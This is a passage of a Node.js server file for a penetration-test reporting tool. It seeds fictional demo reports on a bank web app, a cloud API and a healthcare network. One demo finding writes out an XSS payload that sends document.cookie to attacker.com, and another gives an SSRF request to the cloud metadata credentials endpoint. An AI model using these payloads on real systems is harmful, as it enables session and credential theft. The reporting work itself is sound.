import 'dotenv/config'
import Fastify from 'fastify'
import cors from '@fastify/cors'
import cookie from '@fastify/cookie'
import jwt from '@fastify/jwt'
import multipart from '@fastify/multipart'
import rateLimit from '@fastify/rate-limit'
import helmet from '@fastify/helmet'
import websocket from '@fastify/websocket'
import bcrypt from 'bcrypt'
import { PrismaClient } from '@prisma/client'

// Routes
import authRoutes from './routes/auth.js'
import reportsRoutes from './routes/reports.js'
import sectionsRoutes from './routes/sections.js'
import findingsRoutes from './routes/findings.js'
import findingTemplatesRoutes from './routes/findingTemplates.js'
import uploadsRoutes from './routes/uploads.js'
import reportTemplatesRoutes from './routes/reportTemplates.js'
import settingsRoutes from './routes/settings.js'
import searchRoutes from './routes/search.js'
import usersSelfRoutes from './routes/usersSelf.js'
import exportRoutes from './routes/export.js'
import versionRoutes from './routes/version.js'
import profileRoutes from './routes/profile.js'
import aiRoutes from './routes/ai.js'
import activityRoutes from './routes/activity.js'
import commentsRoutes from './routes/comments.js'
import reportAssigneesRoutes from './routes/reportAssignees.js'
import usersRoutes from './routes/users.js'
import wsRoutes from './routes/ws.js'
import { DEFAULT_FINDING_FIELDS, DEFAULT_SECTIONS, DEFAULT_METADATA_FIELDS, DEFAULT_REPORT_STATUSES, DEFAULT_SEVERITY_COLORS } from './defaults.js'
import { resolveInitialAdminPassword } from './lib/initialAdminPassword.js'
import { assertSecrets } from './lib/validateSecrets.js'

// Initialize Prisma
const prisma = new PrismaClient()

// Initialize Fastify with logging. pino-pretty is a dev-only dep — in
// production we emit plain JSON so log aggregators (Datadog, CloudWatch,
// etc.) can parse it.
const isProd = process.env.NODE_ENV === 'production'
const fastify = Fastify({
  logger: isProd
    ? { level: 'info' }
    : {
        level: 'info',
        transport: {
          target: 'pino-pretty',
          options: {
            colorize: true,
            translateTime: 'HH:MM:ss',
            ignore: 'pid,hostname',
          },
        },
      },
})

// Fail fast on missing/weak secrets before any plugin consumes them. Throwing
// here (rather than at first use) means a misconfigured deploy never starts
// serving with a broken auth or encryption setup.
try {
  assertSecrets()
} catch (err) {
  fastify.log.error(err.message)
  process.exit(1)
}

// Register plugins
await fastify.register(cors, {
  origin: process.env.FRONTEND_URL || 'http://localhost:3000',
  credentials: true
})

// Security headers (HSTS, X-Content-Type-Options, X-Frame-Options, etc.).
// CSP and cross-origin-resource-policy are disabled here: this process is a
// JSON + image API consumed cross-origin by the separately-served SPA, so the
// default restrictive policies would fight the configured CORS and block
// in-app <img> rendering. The frontend's nginx layer owns the page CSP.
await fastify.register(helmet, {
  contentSecurityPolicy: false,
  crossOriginResourcePolicy: false,
})

await fastify.register(cookie, {
  secret: process.env.JWT_SECRET,
  hook: 'onRequest'
})

await fastify.register(jwt, {
  secret: process.env.JWT_SECRET,
  cookie: {
    cookieName: 'token',
    signed: false
  }
})

await fastify.register(multipart, {
  limits: {
    fileSize: 5 * 1024 * 1024 // 5MB
  }
})

await fastify.register(rateLimit, {
  global: false
})

// WebSocket support for live presence and field locks (GET /api/ws). Registered
// at the root so every route context can accept WebSocket connections.
await fastify.register(websocket)

// Make prisma available to routes
fastify.decorate('prisma', prisma)

// Register routes
await fastify.register(authRoutes, { prefix: '/api/auth' })
await fastify.register(reportsRoutes, { prefix: '/api/reports' })
await fastify.register(sectionsRoutes, { prefix: '/api/reports' })
await fastify.register(findingsRoutes, { prefix: '/api/reports' })
await fastify.register(findingTemplatesRoutes, { prefix: '/api/templates/findings' })
await fastify.register(uploadsRoutes, { prefix: '/api/uploads' })
await fastify.register(reportTemplatesRoutes, { prefix: '/api/templates/reports' })
await fastify.register(settingsRoutes, { prefix: '/api/settings' })
await fastify.register(searchRoutes, { prefix: '/api/search' })
await fastify.register(usersSelfRoutes, { prefix: '/api/users' })
await fastify.register(exportRoutes, { prefix: '/api/reports' })
await fastify.register(versionRoutes, { prefix: '/api' })
await fastify.register(profileRoutes, { prefix: '/api/profile' })

// AI assistance, collaboration and user management. These modules declare
// their full paths under /api (e.g. /reports/:reportId/comments, /users, /ws).
await fastify.register(aiRoutes, { prefix: '/api' })
await fastify.register(activityRoutes, { prefix: '/api' })
await fastify.register(commentsRoutes, { prefix: '/api' })
await fastify.register(reportAssigneesRoutes, { prefix: '/api' })
await fastify.register(usersRoutes, { prefix: '/api' })
await fastify.register(wsRoutes, { prefix: '/api' })

// Build version, baked from the git tag at image build (same source /api/version
// uses). Falls back to 'dev' for local/un-tagged runs.
const APP_VERSION = process.env.APP_VERSION || 'dev'

// Health check endpoint
fastify.get('/api/health', async () => {
  return {
    status: 'ok',
    timestamp: new Date().toISOString(),
    version: APP_VERSION
  }
})

// Root endpoint
fastify.get('/', async () => {
  return {
    name: 'NullReport API',
    version: APP_VERSION,
    docs: '/api/health'
  }
})


// Global error handler
fastify.setErrorHandler((error, request, reply) => {
  fastify.log.error(error)

  // Prisma errors
  if (error.code === 'P2002') {
    return reply.status(409).send({ error: 'Resource already exists' })
  }
  if (error.code === 'P2025') {
    return reply.status(404).send({ error: 'Resource not found' })
  }

  // JWT errors
  if (error.code === 'FST_JWT_NO_AUTHORIZATION_IN_HEADER') {
    return reply.status(401).send({ error: 'Unauthorized' })
  }

  // Default error
  const statusCode = error.statusCode || 500
  reply.status(statusCode).send({
    error: statusCode >= 500 ? 'Internal server error' : error.message
  })
})

// Graceful shutdown
const shutdown = async () => {
  fastify.log.info('Shutting down...')
  await fastify.close()
  await prisma.$disconnect()
  process.exit(0)
}

process.on('SIGINT', shutdown)
process.on('SIGTERM', shutdown)

// First-run: Create default admin if no users exist
const setupDefaultAdmin = async () => {
  const userCount = await prisma.user.count()

  if (userCount === 0) {
    const { password: initialPassword, generated } = resolveInitialAdminPassword()
    const hashedPassword = await bcrypt.hash(initialPassword, 10)

    const admin = await prisma.user.create({
      data: {
        username: 'admin',
        password: hashedPassword,
        name: 'Administrator',
        role: 'admin',
        mustChangePassword: true,
        settings: JSON.stringify({
          findingFields: DEFAULT_FINDING_FIELDS,
          defaultSections: DEFAULT_SECTIONS,
          defaultMetadataFields: DEFAULT_METADATA_FIELDS,
          reportStatuses: DEFAULT_REPORT_STATUSES,
          severityColors: DEFAULT_SEVERITY_COLORS,
        })
      }
    })

    fastify.log.info('===========================================')
    fastify.log.info('First run detected! Created default admin:')
    fastify.log.info('  Username: admin')
    if (generated) {
      fastify.log.info(`  Password: ${initialPassword}`)
      fastify.log.info('  (Randomly generated — save it now; you will be asked to change it on first login)')
    } else {
      fastify.log.info('  Password: (from ADMIN_INITIAL_PASSWORD — you will be asked to change it on first login)')
    }
    fastify.log.info('===========================================')

    // Seed the default DOCX report template so the admin can create a
    // report immediately without first uploading one. Idempotent — guarded
    // by a marker file inside DATA_DIR so customers who delete the seed
    // template don't get it back on every restart.
    const { seedDemoTemplateForUser } = await import('./lib/seedDemoTemplate.js')
    await seedDemoTemplateForUser(prisma, admin.id, fastify.log)
  }
}

// Seed ONE example finding template (SQL Injection) so a new user sees the
// format and builds their own library from there. One-time: skip if any exist.
const seedFindingTemplates = async () => {
  const totalTemplates = await prisma.findingTemplate.count()
  if (totalTemplates > 0) return

  const users = await prisma.user.findMany({ select: { id: true } })
  for (const user of users) {

    const templates = [
      {
        title: 'SQL Injection',
        category: 'Injection',
        content: JSON.stringify({
          description: '<p>The application is vulnerable to SQL injection, allowing an attacker to manipulate database queries by injecting malicious SQL code through user-supplied input.</p>',
          details: '<p>During testing, it was identified that user input is concatenated directly into SQL queries without proper sanitization or parameterization. This was confirmed by injecting standard SQL payloads into input fields and observing altered query behavior in the application responses.</p><p>Affected parameters include login forms, search fields, and API query parameters.</p>',
          impact: '<p>An attacker could exploit this vulnerability to:</p><ul><li>Bypass authentication mechanisms</li><li>Extract sensitive data from the database (user credentials, PII, financial records)</li><li>Modify or delete database records</li><li>Potentially gain command execution on the underlying server</li></ul>',
          remediation: '<p>Implement the following remediation steps:</p><ul><li>Use parameterized queries (prepared statements) for all database interactions</li><li>Apply input validation and sanitization using allowlists where possible</li><li>Implement least-privilege database accounts for application connections</li><li>Deploy a Web Application Firewall (WAF) as a defense-in-depth measure</li></ul>',
        }),
      },
    ]

    await prisma.findingTemplate.createMany({
      data: templates.map(t => ({
        ...t,
        description: '',
        createdBy: user.id,
      }))
    })

    fastify.log.info(`Seeded ${templates.length} example finding template for user ${user.id}`)
  }
}

// Seed demo reports (one-time, skip if any exist in the system)
const seedDemoReports = async () => {
  const totalReports = await prisma.report.count()
  if (totalReports > 0) return

  const users = await prisma.user.findMany({ select: { id: true, settings: true } })

  // Link demo reports to whichever DOCX template the seed step created. If a
  // customer deleted it, fall back to the most recent template; if there are
  // none, leave templateId null (UI shows "select a template").
  const defaultTemplate = await prisma.reportTemplate.findFirst({
    orderBy: { createdAt: 'desc' },
    select: { id: true },
  })
  const defaultTemplateId = defaultTemplate?.id || null

  for (const user of users) {

    let findingFields = DEFAULT_FINDING_FIELDS
    try {
      const s = JSON.parse(user.settings)
      if (s.findingFields) findingFields = s.findingFields
    } catch {}

    const baseId = Date.now()

    const reports = [
      // ── Report 1: Web App Pentest (complete, multiple findings) ──
      {
        title: 'Pinnacle Financial Web Application Penetration Test',
        clientName: 'Pinnacle Financial Group',
        status: 'complete',
        metadata: JSON.stringify({
          fields: [
            { id: baseId, name: 'Assessment Date', type: 'date', value: '2025-11-15' },
            { id: baseId + 1, name: 'Report Version', type: 'text', value: '1.2' },
            { id: baseId + 2, name: 'Assessor', type: 'text', value: 'Administrator' },
          ],
          findingFields,
        }),
        sections: [
          {
            title: 'Executive Summary',
            order: 0,
            content: '<p>Pinnacle Financial Group engaged our team to conduct a penetration test of their customer-facing banking web application at <code>app.pinnaclefg.com</code>. The assessment was performed between November 4–15, 2025 using a gray-box methodology with authenticated access to standard customer accounts.</p><p>The application presented a <strong>moderate overall risk posture</strong>. While core authentication mechanisms were generally sound, several significant vulnerabilities were identified in input handling, session management, and access control enforcement. Most notably, a stored cross-site scripting vulnerability in the account messaging feature and an insecure direct object reference in the document retrieval API could allow attackers to compromise customer accounts and access sensitive financial documents.</p><p>We recommend prioritizing remediation of the critical and high-severity findings before the next production release cycle.</p>',
          },
          {
            title: 'Scope',
            order: 1,
            content: '<p>The following targets were in scope for this engagement:</p><ul><li><strong>Primary application:</strong> <code>https://app.pinnaclefg.com</code></li><li><strong>API endpoints:</strong> <code>https://api.pinnaclefg.com/v2/*</code></li><li><strong>Authentication service:</strong> <code>https://auth.pinnaclefg.com</code></li></ul><p>The following were explicitly excluded:</p><ul><li>Third-party payment processor integrations</li><li>Physical infrastructure and network-level testing</li><li>Denial of service testing</li></ul>',
          },
          {
            title: 'Methodology',
            order: 2,
            content: '<p>Testing followed the OWASP Testing Guide v4.2 framework and included the following phases:</p><ol><li><strong>Reconnaissance:</strong> Passive and active information gathering, technology fingerprinting, and endpoint enumeration</li><li><strong>Authentication Testing:</strong> Credential policies, session management, multi-factor authentication bypass attempts</li><li><strong>Authorization Testing:</strong> Horizontal and vertical privilege escalation, IDOR testing across all API endpoints</li><li><strong>Input Validation:</strong> SQL injection, XSS (reflected, stored, DOM-based), command injection, and template injection across all user-controllable inputs</li><li><strong>Business Logic:</strong> Transaction flow manipulation, race conditions, and workflow bypass testing</li></ol>',
          },
          {
            title: 'Findings Summary',
            order: 3,
            content: '<p>A total of <strong>5 findings</strong> were identified during the assessment:</p><ul><li><strong>Critical:</strong> 1</li><li><strong>High:</strong> 1</li><li><strong>Medium:</strong> 2</li><li><strong>Low:</strong> 1</li></ul><p>The critical finding relates to a stored XSS vulnerability that could enable full account takeover. The high-severity IDOR allows unauthorized access to other customers\' financial documents. Both require immediate attention.</p>',
          },
          {
            title: 'Recommendations',
            order: 4,
            content: '<p>Based on our findings, we recommend the following prioritized actions:</p><ol><li><strong>Immediate (0–7 days):</strong> Remediate the stored XSS vulnerability in the messaging feature by implementing server-side HTML sanitization</li><li><strong>Short-term (1–2 weeks):</strong> Add authorization checks to the document retrieval API to prevent IDOR. Regenerate session tokens upon authentication.</li><li><strong>Medium-term (1 month):</strong> Deploy Content Security Policy headers across all application pages. Implement rate limiting on authentication endpoints.</li><li><strong>Ongoing:</strong> Integrate SAST/DAST tools into the CI/CD pipeline and conduct quarterly penetration tests.</li></ol>',
          },
        ],
        findings: [
          {
            title: 'Stored Cross-Site Scripting in Account Messaging',
            severity: 'critical',
            cvssScore: '9.1',
            cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:H/I:H/A:N',
            order: 0,
            content: {
              description: '<p>The account messaging feature stores user-supplied HTML content without sanitization, allowing an attacker to inject persistent JavaScript that executes in other users\' browser sessions.</p>',
              details: '<p>When composing a message to another customer or to support staff, the message body accepts arbitrary HTML. The injected content is stored in the database and rendered without encoding when the recipient views the message.</p><p>A payload such as <code>&lt;img src=x onerror=fetch(\'https://attacker.com/?\'+document.cookie)&gt;</code> was successfully stored and executed when the message was opened by another user.</p>',
              impact: '<p>An attacker can exploit this to:</p><ul><li>Steal session cookies and authentication tokens from any user who reads a malicious message</li><li>Perform actions on behalf of victims, including initiating financial transfers</li><li>Redirect victims to phishing pages hosted on attacker-controlled infrastructure</li><li>Spread the attack virally through auto-forwarding messages</li></ul>',
              remediation: '<p>Implement the following mitigations:</p><ul><li>Sanitize all user-supplied HTML on the server side using a library such as DOMPurify or sanitize-html before storage</li><li>Apply context-aware output encoding when rendering message content</li><li>Deploy a strict Content Security Policy that blocks inline script execution</li><li>Set session cookies with the HttpOnly and SameSite=Strict attributes</li></ul>',
            },
          },
          {
            title: 'Insecure Direct Object Reference in Document API',
            severity: 'high',
            cvssScore: '7.5',
            cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N',
            order: 1,
            content: {
              description: '<p>The document retrieval API endpoint (<code>/api/v2/documents/:id</code>) does not verify that the authenticated user is authorized to access the requested document, allowing any authenticated user to download other customers\' financial documents.</p>',
              details: '<p>By incrementing the numeric document ID parameter in the API request, it was possible to enumerate and download documents belonging to other customers. The server authenticates the request but does not check document ownership.</p><p>Testing confirmed access to statements, tax forms, and identity verification documents belonging to other accounts.</p>',
              impact: '<ul><li>Unauthorized access to sensitive financial documents (bank statements, tax returns)</li><li>Exposure of personally identifiable information (SSNs, addresses, account numbers)</li><li>Potential regulatory violations (PCI DSS, SOX, GLBA)</li></ul>',
              remediation: '<ul><li>Implement server-side ownership validation on every document access request</li><li>Replace sequential document IDs with non-guessable UUIDs</li><li>Add access control logging and alerting for anomalous document access patterns</li></ul>',
            },
          },
          {
            title: 'Session Fixation on Login',
            severity: 'medium',
            cvssScore: '5.4',
            cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:L/I:L/A:N',
            order: 2,
            content: {
              description: '<p>The application does not regenerate the session identifier after successful authentication, allowing a session fixation attack.</p>',
              details: '<p>The session cookie issued on the login page remains unchanged after the user submits valid credentials. An attacker who can set a known session ID (via a crafted link or XSS) before the victim logs in can subsequently use that session to access the victim\'s authenticated account.</p>',
              impact: '<ul><li>Account hijacking without knowledge of the victim\'s credentials</li><li>Chaining with the stored XSS finding to fully automate the attack</li></ul>',
              remediation: '<ul><li>Regenerate the session identifier immediately after successful authentication</li><li>Invalidate all previous session tokens upon login</li><li>Set session cookies with the Secure and SameSite attributes</li></ul>',
            },
          },
          {
            title: 'Missing Rate Limiting on Authentication Endpoints',
            severity: 'medium',
            cvssScore: '5.3',
            cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N',
            order: 3,
            content: {
              description: '<p>The login and password reset endpoints do not enforce rate limiting, allowing automated brute-force and credential stuffing attacks.</p>',
              details: '<p>Over 10,000 login attempts were submitted in rapid succession without triggering any lockout, delay, or CAPTCHA mechanism. The application returned consistent response times and status codes, enabling efficient credential enumeration.</p>',
              impact: '<ul><li>Brute-force attacks against customer accounts</li><li>Credential stuffing using leaked password databases</li><li>Username enumeration through response timing differences</li></ul>',
              remediation: '<ul><li>Implement progressive rate limiting (e.g., 5 attempts per minute per IP/account)</li><li>Deploy CAPTCHA after 3 failed consecutive attempts</li><li>Return consistent error messages and response times to prevent enumeration</li><li>Monitor and alert on high volumes of failed authentication attempts</li></ul>',
            },
          },
          {
            title: 'Missing Content Security Policy Header',
            severity: 'low',
            cvssScore: '3.1',
            cvssVector: 'CVSS:3.1/AV:N/AC:H/PR:N/UI:R/S:U/C:L/I:N/A:N',
            order: 4,
            content: {
              description: '<p>The application does not set a Content Security Policy (CSP) header, reducing the effectiveness of defense-in-depth measures against cross-site scripting attacks.</p>',
              details: '<p>HTTP responses from all tested endpoints lack the <code>Content-Security-Policy</code> header. While CSP alone does not prevent XSS, it significantly limits the impact of successful injection by restricting the sources from which scripts, styles, and other resources can be loaded.</p>',
              impact: '<ul><li>Increased impact of any XSS vulnerability — inline scripts and external script loading are unrestricted</li><li>No protection against data exfiltration via injected resource loads</li></ul>',
              remediation: '<ul><li>Deploy a CSP header starting with a report-only policy to identify violations</li><li>Progressively tighten the policy to restrict <code>script-src</code>, <code>style-src</code>, and <code>connect-src</code> to trusted origins</li><li>Eliminate inline scripts and use nonce-based or hash-based CSP directives</li></ul>',
            },
          },
        ],
      },

      // ── Report 2: API Security Assessment (in review, different vuln profile) ──
      {
        title: 'CloudVault API Security Assessment',
        clientName: 'CloudVault Technologies',
        status: 'review',
        metadata: JSON.stringify({
          fields: [
            { id: baseId + 10, name: 'Assessment Date', type: 'date', value: '2026-01-20' },
            { id: baseId + 11, name: 'Report Version', type: 'text', value: '1.0' },
            { id: baseId + 12, name: 'Assessor', type: 'text', value: 'Administrator' },
          ],
          findingFields,
        }),
        sections: [
          {
            title: 'Executive Summary',
            order: 0,
            content: '<p>CloudVault Technologies commissioned a security assessment of their REST API platform (<code>api.cloudvault.io</code>) which serves as the backbone for their file storage and sharing SaaS product. The assessment was conducted January 6–20, 2026 using a white-box approach with full API documentation and source code access.</p><p>The API exhibited a <strong>high overall risk posture</strong>. Critical vulnerabilities in the authentication layer — specifically JWT implementation flaws and a server-side request forgery vector — could allow an attacker to gain administrative access and pivot to internal cloud infrastructure. The API also lacks consistent input validation, resulting in multiple injection vectors.</p><p>Given the severity of the findings and the platform\'s role in storing customer data, we strongly recommend halting new feature development until the critical and high-severity issues are resolved.</p>',
          },
          {
            title: 'Scope',
            order: 1,
            content: '<p>The following components were assessed:</p><ul><li><strong>REST API:</strong> <code>https://api.cloudvault.io/v3/*</code> — all 47 documented endpoints</li><li><strong>Authentication service:</strong> JWT issuance, validation, and refresh flows</li><li><strong>Webhook subsystem:</strong> Outbound webhook delivery and URL configuration</li><li><strong>Admin API:</strong> <code>https://api.cloudvault.io/admin/*</code></li></ul><p>Excluded: client-side applications (web, mobile, desktop), underlying AWS infrastructure, and third-party OAuth providers.</p>',
          },
          {
            title: 'Methodology',
            order: 2,
            content: '<p>The assessment followed OWASP API Security Top 10 (2023) guidelines and included:</p><ol><li><strong>API Discovery:</strong> Full endpoint mapping from OpenAPI specification and traffic analysis</li><li><strong>Authentication & Authorization:</strong> JWT token analysis, signature verification bypass, token lifecycle testing, RBAC enforcement across all endpoints</li><li><strong>Injection Testing:</strong> SQL injection, NoSQL injection, SSRF, and command injection across all input parameters</li><li><strong>Data Exposure:</strong> Response body analysis for excessive data, verbose error messages, and information leakage</li><li><strong>Rate Limiting & Resource Consumption:</strong> Abuse testing of file upload, search, and export endpoints</li></ol>',
          },
          {
            title: 'Findings Summary',
            order: 3,
            content: '<p>A total of <strong>4 findings</strong> were identified:</p><ul><li><strong>Critical:</strong> 2</li><li><strong>High:</strong> 1</li><li><strong>Medium:</strong> 1</li></ul><p>Two critical findings — JWT algorithm confusion and SSRF via webhooks — represent the highest risk to the platform. Both provide paths to administrative access or internal infrastructure compromise.</p>',
          },
          {
            title: 'Recommendations',
            order: 4,
            content: '<p>Prioritized remediation plan:</p><ol><li><strong>Immediate (0–48 hours):</strong> Patch the JWT validation library to reject algorithm switching. Implement URL allowlisting on the webhook subsystem.</li><li><strong>Short-term (1 week):</strong> Add authorization middleware to the file sharing endpoints. Deploy input validation on all path and query parameters.</li><li><strong>Medium-term (2–4 weeks):</strong> Implement comprehensive API request logging and anomaly detection. Add rate limiting across all endpoints.</li><li><strong>Long-term:</strong> Adopt an API gateway with built-in threat protection. Establish a bug bounty program for ongoing security coverage.</li></ol>',
          },
        ],
        findings: [
          {
            title: 'JWT Algorithm Confusion',
            severity: 'critical',
            cvssScore: '9.8',
            cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H',
            order: 0,
            content: {
              description: '<p>The API\'s JWT validation accepts tokens signed with the HS256 algorithm using the RSA public key as the HMAC secret, allowing any party with knowledge of the public key to forge valid authentication tokens.</p>',
              details: '<p>The API is configured to use RS256 (asymmetric) for JWT signing but does not explicitly reject HS256 (symmetric) tokens. By obtaining the publicly available RS256 public key and using it as the HS256 shared secret, a crafted token with arbitrary claims (including admin role) was accepted by the API as valid.</p><p>The public key was obtained from the JWKS endpoint at <code>/.well-known/jwks.json</code>.</p>',
              impact: '<ul><li>Complete authentication bypass — forge tokens for any user including administrators</li><li>Full access to all customer data stored on the platform</li><li>Ability to modify or delete any account, file, or configuration</li><li>Potential for mass data exfiltration</li></ul>',
              remediation: '<ul><li>Explicitly configure the JWT library to accept only the RS256 algorithm and reject all others</li><li>Upgrade the JWT library to a version that prevents algorithm confusion by default</li><li>Implement token binding or additional server-side session validation</li><li>Rotate signing keys and invalidate all existing tokens after patching</li></ul>',
            },
          },
          {
            title: 'Server-Side Request Forgery via Webhook Configuration',
            severity: 'critical',
            cvssScore: '9.0',
            cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:L/A:N',
            order: 1,
            content: {
              description: '<p>The webhook configuration endpoint allows users to specify arbitrary callback URLs without server-side validation, enabling an attacker to make the server issue requests to internal services and cloud metadata endpoints.</p>',
              details: '<p>By setting a webhook URL to <code>http://169.254.169.254/latest/meta-data/iam/security-credentials/</code>, the webhook delivery system fetched AWS instance metadata including temporary IAM credentials. Internal services on <code>10.0.x.x</code> were also accessible, including an unprotected Redis instance and an internal admin dashboard.</p>',
              impact: '<ul><li>Access to AWS IAM temporary credentials enabling cloud infrastructure compromise</li><li>Enumeration and access to internal services (Redis, admin panels, monitoring)</li><li>Potential lateral movement to other cloud resources using stolen credentials</li><li>Data exfiltration through outbound webhook delivery logs</li></ul>',
              remediation: '<ul><li>Implement strict URL validation with an allowlist of permitted external domains</li><li>Block requests to private IP ranges, link-local addresses, and cloud metadata endpoints</li><li>Use a dedicated egress proxy for webhook delivery with network-level restrictions</li><li>Assign minimal IAM permissions to the application instance role</li><li>Enable IMDSv2 (token-required) on all EC2 instances</li></ul>',
            },
          },
          {
            title: 'Broken Object-Level Authorization on Shared Files',
            severity: 'high',
            cvssScore: '7.1',
            cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:L/A:N',
            order: 2,
            content: {
              description: '<p>The file sharing API does not validate that the requesting user has been granted access to a shared file, allowing any authenticated user to access or modify files shared between other users.</p>',
              details: '<p>When a file is shared with a specific user via <code>POST /v3/files/:id/share</code>, the resulting share link token is validated, but the <code>GET /v3/shares/:shareId</code> endpoint does not verify the requesting user matches the intended recipient. Any authenticated user with a valid share ID can access the shared file content and metadata.</p><p>Share IDs follow a predictable short-code pattern and can be enumerated.</p>',
              impact: '<ul><li>Unauthorized access to files shared between other users</li><li>Exposure of confidential business documents, contracts, and personal files</li><li>Enumeration of all active shares through predictable share IDs</li></ul>',
              remediation: '<ul><li>Validate that the requesting user matches the share recipient on every share access request</li><li>Replace predictable share codes with cryptographically random tokens (128+ bits)</li><li>Implement share expiration and access logging</li></ul>',
            },
          },
          {
            title: 'Excessive Data in API Error Responses',
            severity: 'medium',
            cvssScore: '5.3',
            cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N',
            order: 3,
            content: {
              description: '<p>API error responses include verbose debugging information such as stack traces, internal file paths, database query fragments, and framework version numbers.</p>',
              details: '<p>Triggering errors through malformed requests or invalid parameters returned JSON responses containing:</p><ul><li>Full Node.js stack traces with internal module paths</li><li>MongoDB query objects revealing collection names and schema structure</li><li>Framework and library version numbers (Express 4.18.2, Mongoose 7.6.1)</li><li>Internal server hostnames and IP addresses</li></ul>',
              impact: '<ul><li>Detailed knowledge of the technology stack aids targeted exploit selection</li><li>Database schema information accelerates injection attacks</li><li>Internal hostnames and IPs support network mapping and lateral movement planning</li></ul>',
              remediation: '<ul><li>Implement a global error handler that returns generic error messages to clients</li><li>Log detailed error information server-side only</li><li>Remove version headers (X-Powered-By) from all API responses</li><li>Ensure debug mode is disabled in all production environments</li></ul>',
            },
          },
        ],
      },

      // ── Report 3: Internal Network Pentest (draft, infrastructure-focused) ──
      {
        title: 'Meridian Healthcare Internal Network Penetration Test',
        clientName: 'Meridian Healthcare Systems',
        status: 'draft',
        metadata: JSON.stringify({
          fields: [
            { id: baseId + 20, name: 'Assessment Date', type: 'date', value: '2026-02-10' },
            { id: baseId + 21, name: 'Report Version', type: 'text', value: '0.1' },
            { id: baseId + 22, name: 'Assessor', type: 'text', value: 'Administrator' },
          ],
          findingFields,
        }),
        sections: [
          {
            title: 'Executive Summary',
            order: 0,
            content: '<p>Meridian Healthcare Systems engaged our team to perform an internal network penetration test of their corporate headquarters network. The assessment simulated a threat actor who has gained initial access to the internal network (e.g., through a compromised workstation, rogue device, or malicious insider). Testing was conducted on-site February 3–10, 2026.</p><p>The internal network exhibited a <strong>high risk posture</strong> driven primarily by flat network architecture, legacy systems running unpatched software, and excessive reliance on shared service accounts. Starting from an unprivileged network position, full domain administrator access was achieved within 4 hours through a chain of credential harvesting and privilege escalation techniques.</p><p>Given the healthcare context and HIPAA compliance requirements, the findings in this report require urgent attention to protect electronic protected health information (ePHI).</p>',
          },
          {
            title: 'Scope',
            order: 1,
            content: '<p>The following network segments were in scope:</p><ul><li><strong>Corporate LAN:</strong> <code>10.10.0.0/16</code> — workstations, printers, and shared resources</li><li><strong>Server VLAN:</strong> <code>10.20.0.0/24</code> — Active Directory, file servers, internal applications</li><li><strong>Medical Devices VLAN:</strong> <code>10.30.0.0/24</code> — assessment limited to discovery and identification only (no exploitation)</li></ul><p>Excluded from testing: patient-facing clinical systems, production EHR databases, and any systems processing live patient data.</p>',
          },
          {
            title: 'Methodology',
            order: 2,
            content: '<p>Testing followed the PTES (Penetration Testing Execution Standard) framework for internal network assessments:</p><ol><li><strong>Network Discovery:</strong> Host enumeration, port scanning, and service identification across all in-scope subnets</li><li><strong>Vulnerability Scanning:</strong> Automated and manual vulnerability assessment of identified services</li><li><strong>Credential Attacks:</strong> LLMNR/NBT-NS poisoning, password spraying, Kerberoasting, and credential relay attacks</li><li><strong>Privilege Escalation:</strong> Local and domain-level escalation from captured credentials</li><li><strong>Lateral Movement:</strong> Pivoting across network segments using compromised accounts</li><li><strong>Domain Compromise:</strong> Attempts to achieve Domain Admin access and assess impact</li></ol>',
          },
          {
            title: 'Findings Summary',
            order: 3,
            content: '<p>A total of <strong>4 findings</strong> were identified:</p><ul><li><strong>Critical:</strong> 1</li><li><strong>High:</strong> 2</li><li><strong>Low:</strong> 1</li></ul><p>The attack chain that led to domain compromise followed this path: LLMNR poisoning captured NTLMv2 hashes → offline cracking recovered a service account password → the service account had local admin rights on a server → credential dumping from that server yielded a Domain Admin hash → pass-the-hash granted full domain control.</p>',
          },
          {
            title: 'Recommendations',
            order: 4,
            content: '<p>Remediation priorities based on attack chain analysis:</p><ol><li><strong>Immediate (0–7 days):</strong> Disable LLMNR and NBT-NS across all network segments via Group Policy. Reset the compromised service account password and review its privilege assignments.</li><li><strong>Short-term (2 weeks):</strong> Implement network segmentation to isolate the server VLAN and medical devices from the corporate LAN. Deploy LAPS (Local Administrator Password Solution) to eliminate shared local admin credentials.</li><li><strong>Medium-term (1–2 months):</strong> Establish a patch management program targeting critical vulnerabilities within 72 hours. Implement tiered administration to separate Domain Admin accounts from daily-use accounts.</li><li><strong>Long-term:</strong> Deploy an EDR solution with credential theft detection. Implement 802.1X network access control. Conduct annual internal penetration tests.</li></ol>',
          },
        ],
        findings: [
          {
            title: 'LLMNR/NBT-NS Poisoning Enables Credential Harvesting',
            severity: 'critical',
            cvssScore: '8.8',
            cvssVector: 'CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H',
            order: 0,
            content: {
              description: '<p>Link-Local Multicast Name Resolution (LLMNR) and NetBIOS Name Service (NBT-NS) are enabled across the corporate network, allowing an attacker on the local network to intercept name resolution requests and capture NTLMv2 credential hashes.</p>',
              details: '<p>Using Responder, LLMNR and NBT-NS broadcast queries were intercepted on the corporate LAN. Within 30 minutes of passive listening, NTLMv2 hashes for 12 unique accounts were captured, including a service account (<code>svc_backup</code>). Offline cracking with hashcat recovered 8 of 12 passwords within 2 hours, including the service account password which was set to <code>Backup2024!</code>.</p><p>The <code>svc_backup</code> account had local administrator rights on 3 servers in the Server VLAN, which was reachable from the corporate LAN due to flat network architecture.</p>',
              impact: '<ul><li>Harvesting of domain credentials from any user on the corporate network</li><li>Initial foothold leading to lateral movement and privilege escalation</li><li>This finding was the entry point for the full domain compromise chain</li></ul>',
              remediation: '<ul><li>Disable LLMNR via Group Policy: Computer Configuration → Administrative Templates → DNS Client → Turn Off Multicast Name Resolution</li><li>Disable NBT-NS on all network interfaces via DHCP options or Group Policy</li><li>Enforce strong password policies (16+ characters) to resist offline cracking</li><li>Deploy SMB signing across all systems to prevent relay attacks</li></ul>',
            },
          },
          {
            title: 'Unpatched Legacy Systems in Server VLAN',
            severity: 'high',
            cvssScore: '8.1',
